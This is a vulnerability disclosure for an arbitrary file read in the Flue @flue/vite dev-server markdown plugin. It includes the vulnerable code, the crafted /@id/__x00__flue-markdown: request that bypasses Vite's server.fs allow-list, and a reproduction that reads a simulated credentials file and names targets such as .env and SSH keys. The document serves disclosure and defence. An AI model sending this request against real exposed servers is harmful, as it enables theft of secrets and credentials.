# Flue `@flue/vite` dev server `flue-markdown:` virtual module arbitrary file read

## Vulnerability Introduction

Flue's `@flue/vite` markdown plugin registers the fixed virtual module prefix `\0flue-markdown:`; `resolveId()` accepts any module ID starting with it, and `load()` passes the remainder directly to `fs.promises.readFile()`. When `vite dev` is exposed to untrusted clients (e.g. via `--host`), an attacker can request `/@id/__x00__flue-markdown:<absolute-path>?import` to read arbitrary files and bypass Vite's `server.fs` allow-list. This issue is unreported in public CVE/GHSA/issue trackers and affects only `vite dev`, not production builds.

**CWE:** CWE-22, CWE-200 · **CVSS 3.1:** 7.5 (`CVSS:3.1/AV:N/AC:L/PR:N/UI:N/S:U/C:H/I:N/A:N`, requires a network-reachable dev server) · **Affected version:** withastro/flue @ main / `@flue/vite` 3.0.0-beta.4 (reproduced on 2026-12-27) · **Repository:** https://github.com/withastro/flue

**Preconditions:** the Flue project uses the `flue()` plugin in `vite.config.ts`; the victim runs `vite dev` and the dev server is reachable by the attacker (e.g. `vite dev --host`, exposed container/cloud dev port, or reverse proxy); production `vite build` / `node dist/server.mjs` is not affected.

## Vulnerability Analysis

**1. Fixed virtual module prefix:** `packages/vite/src/markdown-import-plugin.ts:29` defines a fixed prefix with no random token or allow-list:

```ts
const MARKDOWN_MODULE_PREFIX = '\0flue-markdown:';
```

![markdown-import-plugin.ts — fixed virtual module prefix](https://github.com/chunliunai/picx-images-hosting/raw/master/screenshot-2026-12-27-flue-f1-prefix.png)

**2. `resolveId()` unconditionally accepts any prefixed path:** `markdown-import-plugin.ts:136-137` returns the module ID whenever it starts with the prefix, without checking that the importer exists or that the request comes from a real project import, and without path containment:

```ts
resolveId(source, importer, options) {
    if (source.startsWith(MARKDOWN_MODULE_PREFIX)) return source;
```

Vite treats `\0`-prefixed modules as plugin-owned virtual modules; a request for `/@id/__x00__flue-markdown:<path>` is decoded to `\0flue-markdown:<path>` and passed to this plugin's `load()`, bypassing Vite's `server.fs` checks for normal file requests.

![markdown-import-plugin.ts — resolveId returns any flue-markdown module](https://github.com/chunliunai/picx-images-hosting/raw/master/screenshot-2026-12-27-flue-f1-resolve.png)

**3. `load()` reads and returns arbitrary files:** `markdown-import-plugin.ts:190-194` slices the path from the module ID and calls `fs.promises.readFile()` directly, returning the content as a JavaScript module without `realpath`, project-root containment, or sensitive-file blocking:

```ts
async load(id) {
    if (id.startsWith(MARKDOWN_MODULE_PREFIX)) {
        const markdownPath = id.slice(MARKDOWN_MODULE_PREFIX.length);
        this.addWatchFile(markdownPath);
        return `export default ${JSON.stringify(await fs.promises.readFile(markdownPath, 'utf8'))};`;
    }
```

The plugin defines `SENSITIVE_DIRECTORIES` / `SENSITIVE_FILE_PATTERNS` constants, but they are only used for skill packaging; the `flue-markdown:` branch does not use them.

![markdown-import-plugin.ts — load readFile's arbitrary path and returns export default](https://github.com/chunliunai/picx-images-hosting/raw/master/screenshot-2026-12-27-flue-f1-load.png)

**4. Trigger:** request:

```http
GET /@id/__x00__flue-markdown:<absolute-path>?import HTTP/1.1
Host: <exposed-dev-server>
```

The `?import` query makes Vite handle the request as a JS module; the plugin's `load()` returns `export default "<file content>";`, exposing any readable file (e.g. `.env`, cloud provider credentials, `~/.ssh/id_rsa`). A direct `/@fs/<absolute-path>` request for the same file is rejected by Vite's `server.fs` allow-list with 403.

## Vulnerability Reproduction

A minimal Flue project was created with real `@flue/vite@3.0.0-beta.4`, `@flue/runtime@3.0.0-beta.4`, and Vite 8.3.8:

```text
flue-f1-poc/
├── app/
│   ├── vite.config.ts          # plugins: [flue()]
│   ├── flue.config.ts          # target: 'node'
│   ├── src/app.ts
│   ├── src/agents/assistant.ts # imports assistant.md normally
│   ├── src/instructions/assistant.md
│   └── .env                    # simulated project credentials
└── outside-secret/
    └── credentials.txt         # simulated sensitive file outside project root
```

`vite.config.ts`:

```ts
import { flue } from '@flue/vite';
import { defineConfig } from 'vite';

export default defineConfig({
  plugins: [flue()],
});
```

`src/agents/assistant.ts` imports a project-local Markdown file normally:

```ts
'use agent';
import { useModel } from '@flue/runtime';
import instructions from '../instructions/assistant.md';

export function Assistant() {
  useModel('openai/gpt-4o-mini');
  return instructions;
}
```

The dev server is started on all interfaces to simulate an exposed development server:

```bash
npx vite dev --host 0.0.0.0 --port 18101 --strictPort
```

Vite prints network addresses including `http://192.168.0.103:18101/`, making the dev server reachable through the network interface:

![VITE v8.3.8 dev server — exposed Network addresses](https://github.com/chunliunai/picx-images-hosting/raw/master/screenshot-2026-12-27-flue-f1-devserver.png)

### 1. Baseline: Vite blocks the file outside the project root

Requesting the outside-root file via Vite's `/@fs/` path through the exposed address:

```http
GET /@fs/C:/Users/sb/Downloads/flue-f1-poc/outside-secret/credentials.txt HTTP/1.1
Host: 192.168.0.103:18101
Accept: */*
```

returns `403 Forbidden` with an explicit message that the file `is outside of Vite serving allow list` and the only allowed directory is `C:/Users/sb/Downloads/flue-f1-poc/app`:

![Direct /@fs/ request — 403 Restricted, blocked by Vite server.fs](https://github.com/chunliunai/picx-images-hosting/raw/master/screenshot-2026-12-27-flue-f1-blocked-packet.png)

### 2. Reading arbitrary files via the `flue-markdown:` virtual module

Requesting the fixed-prefix virtual module with `?import`:

```http
GET /@id/__x00__flue-markdown:C:/Users/sb/Downloads/flue-f1-poc/outside-secret/credentials.txt?import HTTP/1.1
Host: 192.168.0.103:18101
Accept: */*
```

returns `200 OK` with `Content-Type: text/javascript`, containing the complete contents of the outside-root `credentials.txt`:

```text
export default "FLUE_F1_FILE_READ_OK\ncloud_provider_key=FLUE_F1_OUTSIDE_ROOT_SECRET_7c4e91\n";
```

The full Request / Response evidence card below is unredacted and untruncated, including response headers and the full sourceMappingURL:

![flue-markdown virtual module request — 200 OK returns the outside-root sensitive file contents](https://github.com/chunliunai/picx-images-hosting/raw/master/screenshot-2026-12-27-flue-f1-exploit-packet.png)

The request was sent to the exposed LAN address `192.168.0.103:18101`, demonstrating that with an exposed `vite dev` server (`--host` / exposed port), a remote untrusted client can bypass Vite's file-access restrictions and read arbitrary readable files. Production `vite build` / `node dist/server.mjs` does not load this virtual module and is unaffected.
